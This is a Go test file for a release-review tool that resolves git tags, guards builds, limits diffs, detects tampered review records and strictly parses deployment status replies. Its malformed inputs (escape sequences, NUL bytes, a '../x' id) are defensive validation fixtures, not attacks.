		{"lightweight", func(f *fake) { f.set("git_ref_tags_"+TAG, ref("commit", SHA)) }, SHA, "", ""},
		{"annotated, nested 5", func(f *fake) {
			prev := SHA
			typ := "commit"
			for i := 5; i >= 1; i-- {
				o := fmt.Sprintf("%040x", 0xf00+i)
				f.set("git_tags_"+o, `{"object":{"type":"`+typ+`","sha":"`+prev+`"}}`)
				prev, typ = o, "tag"
			}
			f.set("git_ref_tags_"+TAG, ref("tag", prev))
		}, SHA, "", ""},
		{"annotated, nested 6", func(f *fake) {
			prev := SHA
			typ := "commit"
			for i := 6; i >= 1; i-- {
				o := fmt.Sprintf("%040x", 0xf00+i)
				f.set("git_tags_"+o, `{"object":{"type":"`+typ+`","sha":"`+prev+`"}}`)
				prev, typ = o, "tag"
			}
			f.set("git_ref_tags_"+TAG, ref("tag", prev))
		}, "", CodeTagUnresolvable, "too many nested annotated tags"},
		{"tag missing", func(f *fake) { f.del("git_ref_tags_" + TAG) }, "", CodeTagUnresolvable, "cannot resolve tag " + TAG + " in Keisi-LLC/HaHRegistration"},
		{"tag pointing at a tree", func(f *fake) { f.set("git_ref_tags_"+TAG, ref("tree", OTHER_SHA)) }, "", CodeTagNotCommit, "does not point at a commit"},
		{"a different ref", func(f *fake) {
			f.set("git_ref_tags_"+TAG, `{"ref":"refs/tags/v2026.12.04.1","object":{"type":"commit","sha":"`+SHA+`"}}`)
		}, "", CodeTagUnresolvable, "GitHub returned a different ref"},
		{"an array (a prefix match)", func(f *fake) { f.set("git_ref_tags_"+TAG, "["+ref("commit", SHA)+"]") }, "", CodeTagUnresolvable, "cannot resolve"},
		{"bad commit id", func(f *fake) { f.set("git_ref_tags_"+TAG, ref("commit", "BBBB")) }, "", CodeTagUnresolvable, "bad commit id"},
		{"bad tag object id", func(f *fake) { f.set("git_ref_tags_"+TAG, ref("tag", "../x")) }, "", CodeTagUnresolvable, "bad tag object id"},
		{"tag object unreadable", func(f *fake) { f.del("git_tags_" + TAGOBJ) }, "", CodeTagUnresolvable, "cannot read annotated tag"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			f := newCase(t, "", "")
			tc.setup(f)
			got, err := f.reviewer(t, Options{}).ResolveTag(ctx, "Keisi-LLC/HaHRegistration", TAG)
			noTokenLeak(t, f, err)
			if tc.code == "" {
				if err != nil || got != tc.want {
					t.Fatalf("%q %v", got, err)
				}
				return
			}
			wantCode(t, err, tc.code, tc.msg)
		})
	}
}

// "tag moved after confirmation": a tag that moves between ResolveTag and
// RecheckTag (the second call of the same path gets the ".2" fixture).
func TestRecheckTagMoved(t *testing.T) {
	f := newCase(t, "", "")
	f.set("git_ref_tags_"+TAG+".2", `{"ref":"refs/tags/`+TAG+`","object":{"type":"commit","sha":"`+OTHER_SHA+`"}}`)
	r := f.reviewer(t, Options{})
	sha, err := r.ResolveTag(ctx, "Keisi-LLC/HaHRegistration", TAG)
	if err != nil || sha != SHA {
		t.Fatal(sha, err)
	}
	err = r.RecheckTag(ctx, "Keisi-LLC/HaHRegistration", TAG, sha)
	wantCode(t, err, CodeTagMoved, "tag "+TAG+" moved while you were reading: was "+SHA+", now "+OTHER_SHA)
	// And one that does not move.
	f = newCase(t, "", "")
	r = f.reviewer(t, Options{})
	if err := r.RecheckTag(ctx, "Keisi-LLC/HaHRegistration", TAG, SHA); err != nil {
		t.Fatal(err)
	}
}

// The Kirkpatrick guard: "kirkpatrick PostgreSQL build refused on keisi-ovh",
// "kirkpatrick SQLite build ships to keisi-ovh", "kirkpatrick go.mod
// unreadable: refused (fail closed)", "other apps skip the go.mod check".
func TestPlanGoModGuard(t *testing.T) {
	for _, tc := range []struct {
		name, app, repo, target, gomod string
		code                           Code
		msg                            string
	}{
		{"PostgreSQL build refused on keisi-ovh", "kirkpatrick", "Keisi-LLC/kirkpatrick", "keisi-ovh",
			"module github.com/Keisi-LLC/kirkpatrick\n\nrequire (\n\tgithub.com/jackc/pgx/v5 v5.7.1\n)\n", CodeGoModGuard, "go.mod requires github.com/jackc/pgx"},
		{"SQLite build ships to keisi-ovh", "kirkpatrick", "Keisi-LLC/kirkpatrick", "keisi-ovh",
			"module github.com/Keisi-LLC/kirkpatrick\n\nrequire modernc.org/sqlite v1.34.0\n", "", ""},
		{"go.mod unreadable: refused", "kirkpatrick", "Keisi-LLC/kirkpatrick", "keisi-ovh", "", CodeGoModUnreadable, "cannot rule out"},
		{"PostgreSQL build to keisi-home", "kirkpatrick", "Keisi-LLC/kirkpatrick", "keisi-home", "require github.com/jackc/pgx/v5 v5\n", "", ""},
		{"other apps skip the go.mod check", "sharedgrove", "Keisi-LLC/HaHRegistration", "keisi-ovh", "", "", ""},
	} {
		t.Run(tc.name, func(t *testing.T) {
			f := newCase(t, tc.app, tc.repo)
			if tc.gomod != "" {
				f.set("contents_go.mod", tc.gomod)
			}
			_, err := plan(t, f, tc.app, TAG, tc.target, liveBase, PlanOptions{})
			if tc.code != "" {
				wantCode(t, err, tc.code, tc.msg)
				return
			}
			if err != nil {
				t.Fatal(err)
			}
			asked := f.requested("/contents/go.mod?ref=" + SHA)
			if asked != (tc.app == "kirkpatrick" && tc.target == "keisi-ovh") {
				t.Errorf("go.mod asked: %v", asked)
			}
		})
	}
}

// "d when GitHub will not give the diff", "d with a diff over 16 MiB": the
// hub refuses; an empty diff is no files.
func TestPlanFullDiff(t *testing.T) {
	name := "compare_" + BASE_SHA + "..." + SHA + ".diff"
	f := newCase(t, "", "")
	f.del(name)
	_, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{})
	wantCode(t, err, CodeDiffUnavailable, "GitHub did not give the full diff; read it at https://github.com/Keisi-LLC/HaHRegistration/compare/"+BASE_SHA+"..."+SHA)

	f = newCase(t, "", "")
	f.setb(name, make([]byte, DiffMaxBytes+1))
	_, err = plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{AllowLarge: true})
	wantCode(t, err, CodeDiffUnavailable, "larger than 16 MiB")

	f = newCase(t, "", "")
	f.setb(name, []byte(strings.Repeat("a", DiffMaxBytes-1)+"\n"))
	rv, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{})
	if err != nil || rv.Diff.Lines != DiffMaxBytes/LineMax+1 {
		t.Fatalf("exactly 16 MiB: %v", err)
	}

	f = newCase(t, "", "")
	f.set(name, "")
	rv, err = plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{})
	if err != nil || rv.Diff.Lines != 0 || len(rv.Diff.Files) != 0 {
		t.Fatalf("empty diff: %v %+v", err, rv.Diff)
	}
}

// The Review round-trips through JSON, with its version; a stored review
// that was tampered with is refused.
func TestReviewRoundTrip(t *testing.T) {
	f := newCase(t, "", "")
	f.set("compare_"+BASE_SHA+"..."+SHA+".diff", "pre\x1b\n"+hostileDiff)
	rv, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{})
	if err != nil {
		t.Fatal(err)
	}
	b, err := rv.Marshal()
	if err != nil {
		t.Fatal(err)
	}
	back, err := UnmarshalReview(b)
	if err != nil {
		t.Fatal(err)
	}
	b2, _ := back.Marshal()
	if string(b) != string(b2) {
		t.Fatalf("round trip differs")
	}
	fp1, _ := rv.Fingerprint()
	fp2, _ := back.Fingerprint()
	if fp1 != fp2 || len(fp1) != 64 {
		t.Errorf("fingerprints %s %s", fp1, fp2)
	}
	var m map[string]any
	json.Unmarshal(b, &m)
	if m["version"] != float64(ReviewVersion) {
		t.Errorf("version %v", m["version"])
	}
	for _, tc := range []struct{ name, from, to string }{
		{"version", `"version":1`, `"version":2`},
		{"non-ASCII text", `"headline_subject":"Release the thing"`, `"headline_subject":"Release\u001b the thing"`},
		{"unknown field", `"version":1`, `"version":1,"extra":true`},
		{"digest", `"lines":[{"n":2`, `"lines":[{"n":2,"class":"h","text":"x"},{"n":2`},
		{"bad commit", `"commit":"` + SHA, `"commit":"` + strings.ToUpper(SHA)},
		{"bad class", `"class":"k"`, `"class":"script"`},
	} {
		bad := strings.Replace(string(b), tc.from, tc.to, 1)
		if bad == string(b) {
			t.Errorf("%s: fixture did not change", tc.name)
			continue
		}
		if _, err := UnmarshalReview([]byte(bad)); !errors.Is(err, CodeReviewBad) {
			t.Errorf("%s: %v", tc.name, err)
		}
	}
	if _, err := UnmarshalReview(append(b, []byte(" {}")...)); !errors.Is(err, CodeReviewBad) {
		t.Errorf("trailing data accepted")
	}
}

// keisi-ship-test.sh bad_reply cases (lines 945-976), and the good forms.
func TestParseLive(t *testing.T) {
	good := []struct {
		reply string
		want  LiveState
	}{
		{"keisi-live sharedgrove none\n", LiveState{Kind: LiveNone}},
		{"keisi-live sharedgrove unknown\n", LiveState{Kind: LiveUnknown}},
		{"keisi-live sharedgrove " + BASE_SHA + " " + BASE_TAG + " " + BASE_WHEN + "\n", liveBase},
	}
	for _, g := range good {
		got, err := ParseLive("sharedgrove", []byte(g.reply))
		if err != nil || got != g.want {
			t.Errorf("%q: %+v %v", g.reply, got, err)
		}
	}
	bad := []struct{ name, reply, shown string }{
		{"empty", "", "(empty)"},
		{"two lines", "keisi-live sharedgrove none\nkeisi-live sharedgrove none\n", "  | keisi-live sharedgrove none"},
		{"no newline", "keisi-live sharedgrove none", "  | keisi-live sharedgrove none"},
		{"wrong app", "keisi-live nope none\n", "  | keisi-live nope none"},
		{"a reply for another app", "keisi-live citadel " + BASE_SHA + " " + BASE_TAG + " " + BASE_WHEN + "\n", "  | keisi-live citadel " + BASE_SHA},
		{"bad sha (39 hex)", "keisi-live sharedgrove " + BASE_SHA[1:] + " " + BASE_TAG + " " + BASE_WHEN + "\n", "  | keisi-live sharedgrove " + BASE_SHA[1:] + " "},
		{"bad sha (upper case)", "keisi-live sharedgrove " + strings.ToUpper(BASE_SHA) + " " + BASE_TAG + " " + BASE_WHEN + "\n", "  | keisi-live sharedgrove BBBB"},
		{"bad tag", "keisi-live sharedgrove " + BASE_SHA + " v2026.12.1 " + BASE_WHEN + "\n", " v2026.12.1 "},
		{"bad time (letter)", "keisi-live sharedgrove " + BASE_SHA + " " + BASE_TAG + " 2026-12-01T10:00:0xZ\n", " 2026-12-01T10:00:0xZ"},
		{"bad time (space)", "keisi-live sharedgrove " + BASE_SHA + " " + BASE_TAG + " 2026-12-01 10:00:00Z\n", " 2026-12-01 10:00:00Z"},
		{"trailing junk after a commit", "keisi-live sharedgrove " + BASE_SHA + " " + BASE_TAG + " " + BASE_WHEN + " junk\n", "2026-12-01T10:00:00Z junk"},
		{"trailing junk after none", "keisi-live sharedgrove none x\n", "  | keisi-live sharedgrove none x"},
		{"two spaces", "keisi-live sharedgrove  none\n", "  | keisi-live sharedgrove  none"},
		{"a tab", "keisi-live\tsharedgrove none\n", "  | keisi-live  sharedgrove none"},
		{"an escape sequence", "keisi-live sharedgrove none\033[2K\n", "  | keisi-live sharedgrove none?[2K"},
		{"a carriage return", "keisi-live sharedgrove unknown\r\n", "  | keisi-live sharedgrove unknown?"},
		{"a NUL byte", "keisi-live sharedgrove none\000\n", "  | keisi-live sharedgrove none?"},
		{"bare state", "none\n", "  | none"},
		{"a 300-byte line", "keisi-live sharedgrove none" + fmt.Sprintf("%0272d", 0) + "\n", "[cut: +"},
	}
	for _, b := range bad {
		t.Run(b.name, func(t *testing.T) {
			_, err := ParseLive("sharedgrove", []byte(b.reply))
			wantCode(t, err, CodeLiveBad, b.shown)
			for _, c := range []byte(err.Error()) {
				if (c < 0x20 || c > 0x7e) && c != '\n' {
					t.Errorf("unscrubbed byte %#x", c)
				}
			}
		})
	}
	if n := len("keisi-live sharedgrove none" + fmt.Sprintf("%0272d", 0) + "\n"); n != 300 {
		t.Errorf("the 300-byte fixture is %d bytes", n)
	}
}

func TestValidators(t *testing.T) {
	for _, s := range []string{"v2026.12.04", "v2026.12.04.1", "v2026.12.04.12", "v2026.12.04.123", "v0000.00.00"} {
		if !ValidTag(s) {
			t.Errorf("ValidTag(%q)", s)
		}
	}
	for _, s := range []string{BASE_SHA, SHA} {
		if !ValidSHA(s) {
			t.Errorf("ValidSHA(%q)", s)
		}
	}
	for _, s := range []string{BASE_SHA[1:], BASE_SHA + "0", strings.ToUpper(BASE_SHA), "v2026.12.01", "", BASE_SHA[1:] + "g"} {
		if ValidSHA(s) {
			t.Errorf("ValidSHA(%q)", s)
		}
	}
	if !ValidWhen(BASE_WHEN) || ValidWhen("2026-12-01T10:00:0xZ") || ValidWhen("2026-12-01 10:00:00Z") {
		t.Errorf("ValidWhen")
	}
	if err := (Config{Apps: map[string]App{"Bad": {Repo: "x/y", Targets: []string{"t"}}}}).Validate(); err == nil {
		t.Errorf("bad app name accepted")
	}
	if err := (Config{Apps: map[string]App{"a": {Repo: "x", Targets: []string{"t"}}}}).Validate(); err == nil {
		t.Errorf("bad repo accepted")
	}
}

// The tag listing is read page by page (keisi-ship reads one page): a tag
// in range on the second page is found; an API that ignores the page
// number stops after the first repeat; more than TagMaxPages pages is
// "could not list".
func TestRangeTagsPages(t *testing.T) {
	name := "git_matching-refs_tags_v"
	page := func(from, n int) string {
		var refs []string
		for i := from; i < from+n; i++ {
			refs = append(refs, fmt.Sprintf(`{"ref":"refs/tags/v2025.%02d.%02d.%d","object":{"type":"commit","sha":"%040x"}}`, 1+i/28%12, 1+i%28, i, 0xf000+i))
		}
		return "[" + strings.Join(refs, ",") + "]"
	}
	inRange := `{"ref":"refs/tags/v2026.12.03.1","object":{"type":"commit","sha":"` + C2 + `"}}`

	f := newCase(t, "", "")
	f.set(name+".1", page(0, TagPageSize))
	f.set(name+".2", "["+inRange+"]")
	rv, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{})
	if err != nil {
		t.Fatal(err)
	}
	if !slices.Equal(rv.RangeTags, []string{"v2026.12.03.1"}) || !rv.RangeTagsListed {
		t.Fatalf("a tag on page 2: %v %v", rv.RangeTags, rv.RangeTagsListed)
	}
	if !f.requested("/git/matching-refs/tags/v?per_page=100&page=1") || !f.requested("/git/matching-refs/tags/v?per_page=100&page=2") ||
		f.requested("page=3") {
		t.Fatalf("pages asked: %v", f.requests())
	}

	// The same full page again: stop, no error.
	f = newCase(t, "", "")
	f.set(name, page(0, TagPageSize))
	if _, err := ListTagRefs(t.Context(), f.reviewer(t, Options{}).gh, "Keisi-LLC/HaHRegistration"); err != nil || f.requested("page=3") {
		t.Fatalf("repeated page: %v", err)
	}

	// Endless fresh pages: an error, so "(could not list tags)".
	f = newCase(t, "", "")
	for i := 1; i <= TagMaxPages+1; i++ {
		f.set(name+"."+strconv.Itoa(i), page(i*TagPageSize, TagPageSize))
	}
	rv, err = plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{})
	if err != nil {
		t.Fatal(err)
	}
	if rv.RangeTagsListed || f.requested(fmt.Sprintf("page=%d", TagMaxPages+1)) {
		t.Fatalf("past the page cap: %v", rv.RangeTagsListed)
	}
}

// MaxDiffLines: a diff of more lines (counted after Scrub, continuation
// lines included) is refused before it is split.
func TestPlanMaxDiffLines(t *testing.T) {
	name := "compare_" + BASE_SHA + "..." + SHA + ".diff"
	for _, tc := range []struct {
		body string
		max  int
		ok   bool
	}{
		{strings.Repeat("x\n", 10), 10, true},
		{strings.Repeat("x\n", 11), 10, false},
		{strings.Repeat("x\n", 9) + "x", 10, true},
		{strings.Repeat("x\n", 10) + "x", 10, false},
		// One 450-character line is three after wrapping.
		{strings.Repeat("y", 450) + "\n", 2, false},
		{strings.Repeat("y", 450) + "\n", 3, true},
		{strings.Repeat("x\n", 1000), 0, true},
	} {
		f := newCase(t, "", "")
		f.set(name, tc.body)
		rv, err := plan(t, f, "sharedgrove", TAG, "keisi-ovh", liveBase, PlanOptions{MaxDiffLines: tc.max})
		if tc.ok {
			if err != nil || rv.Diff == nil {
				t.Errorf("%d lines max %d: %v", strings.Count(tc.body, "\n"), tc.max, err)
			}
			continue
		}
		wantCode(t, err, CodeDiffTooLong, "too large for the hub; use keisi-ship")
	}
}
